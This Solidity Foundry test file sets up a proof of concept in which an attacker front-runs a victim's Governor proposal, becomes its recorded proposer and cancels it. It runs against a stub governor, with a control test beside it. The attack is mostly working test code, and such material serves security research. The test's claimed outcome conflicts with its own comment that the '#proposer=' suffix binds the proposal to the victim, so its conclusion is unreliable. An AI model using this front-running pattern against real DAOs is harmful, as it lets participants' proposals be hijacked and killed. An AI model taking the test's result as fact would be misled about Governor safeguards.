// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../contracts/governance/Governor.sol";

contract SimpleGovernor is Governor {
    constructor() Governor("SimpleGovernor") {}

    function clock() public view override returns (uint48) {
        return uint48(block.number);
    }

    function CLOCK_MODE() public pure override returns (string memory) {
        return "mode=blocknumber&from=default";
    }

    function COUNTING_MODE() public pure override returns (string memory) {
        return "support=bravo&quorum=for,abstain";
    }

    function votingDelay() public pure override returns (uint256) {
        return 1;
    }

    function votingPeriod() public pure override returns (uint256) {
        return 10;
    }

    function quorum(uint256) public pure override returns (uint256) {
        return 0;
    }

    function hasVoted(uint256, address) public pure override returns (bool) {
        return false;
    }

    function _quorumReached(uint256) internal pure override returns (bool) {
        return true;
    }

    function _voteSucceeded(uint256) internal pure override returns (bool) {
        return true;
    }

    function _getVotes(address, uint256, bytes memory) internal pure override returns (uint256) {
        return 1;
    }

    function _countVote(uint256, address, uint8, uint256, bytes memory) internal override {}
}

/// A proposer account (EOA-like actor). Sending it ETH makes it submit its configured
/// proposal; if `cancelAfter` is set it also cancels it right away (griefing).
contract ProposerActor {
    Governor public gov;
    address[] internal targets;
    uint256[] internal values;
    bytes[] internal calldatas;
    string internal description;
    bool internal cancelAfter;

    constructor(Governor gov_) {
        gov = gov_;
    }

    function configure(
        address[] memory t,
        uint256[] memory v,
        bytes[] memory c,
        string memory d,
        bool cancel_
    ) external {
        targets = t;
        values = v;
        calldatas = c;
        description = d;
        cancelAfter = cancel_;
    }

    receive() external payable {
        gov.propose(targets, values, calldatas, description);
        if (cancelAfter) {
            gov.cancel(targets, values, calldatas, keccak256(bytes(description)));
        }
    }
}

contract GovernorFrontrunTest is Test {
    Governor gov;
    ProposerActor victim;
    ProposerActor attacker;

    address[] targets;
    uint256[] values;
    bytes[] calldatas;
    string description;
    uint256 proposalId;

    function setUp() public {
        vm.roll(100);
        gov = new SimpleGovernor();
        victim = new ProposerActor(gov);
        attacker = new ProposerActor(gov);
        vm.label(address(victim), "victim");
        vm.label(address(attacker), "attacker");

        targets.push(address(0xBEEF));
        values.push(0);
        calldatas.push(hex"");
        // The victim binds the proposal to itself with the "#proposer=0x..." suffix.
        description = string(abi.encodePacked("Fund the grants program#proposer=", _toHex(address(victim))));
        proposalId = gov.hashProposal(targets, values, calldatas, keccak256(bytes(description)));

        victim.configure(targets, values, calldatas, description, false);
        // Attacker copies the victim's pending proposal from the mempool and also cancels it.
        attacker.configure(targets, values, calldatas, description, true);
    }

    function _toHex(address a) internal pure returns (string memory) {
        bytes memory alphabet = "0123456789abcdef";
        bytes20 b = bytes20(a);
        bytes memory out = new bytes(42);
        out[0] = "0";
        out[1] = "x";
        for (uint256 i = 0; i < 20; i++) {
            out[2 + i * 2] = alphabet[uint8(b[i] >> 4)];
            out[3 + i * 2] = alphabet[uint8(b[i] & 0x0f)];
        }
        return string(out);
    }

    /// Proof: the attacker front-runs the victim's propose() with identical parameters,
    /// becomes the recorded proposer and cancels it, so the victim's proposal is dead.
    function test_frontrunHijacksAndKillsProposal() public {
        // Attacker's transaction lands first (front-run).
        payable(address(attacker)).call{value: 0}("");
        // Victim's own transaction lands second.
        payable(address(victim)).call{value: 0}("");

        assertEq(gov.proposalProposer(proposalId), address(attacker), "attacker owns the victim's proposal id");
        assertEq(uint256(gov.state(proposalId)), uint256(IGovernor.ProposalState.Canceled), "victim's proposal was killed");
    }

    /// Control: without a front-runner the victim creates its suffixed proposal normally.
    function test_victimProposesWhenUncontested() public {
        payable(address(victim)).call{value: 0}("");
        assertEq(gov.proposalProposer(proposalId), address(victim));
        assertEq(uint256(gov.state(proposalId)), uint256(IGovernor.ProposalState.Pending));
    }
}
